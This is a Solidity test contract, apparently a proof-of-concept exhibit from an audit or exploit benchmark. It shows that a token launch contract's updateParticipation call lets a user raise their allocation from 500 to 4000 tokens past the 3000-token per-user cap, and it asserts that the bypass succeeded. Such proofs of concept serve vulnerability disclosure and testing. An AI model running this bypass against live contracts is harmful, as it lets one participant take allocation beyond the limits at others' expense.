// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_252_L02_r1 is ExhibitHarness {
    bytes32 internal constant GROUP_ID = keccak256("L02-group");
    bytes32 internal constant USER_ID = keccak256("L02-user");
    bytes32 internal constant INIT_ID = keccak256("L02-init");
    bytes32 internal constant NEW_ID = keccak256("L02-new");

    function exploit() internal override {
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _createGroup();
        _participate();
        _updateAndAssert();
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: INIT_ID,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateAndAssert() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: INIT_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 4000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user1);
        bool ok = _bypass(
            "updateParticipation exceeding maxTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        assertEq(info.tokenAmount, 4000e18, "tokenAmount not inflated");
        assertGt(info.tokenAmount, 3000e18, "max allocation not bypassed");
        assertEq(launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID), 2250e18, "userTokens mismatch");
    }
}
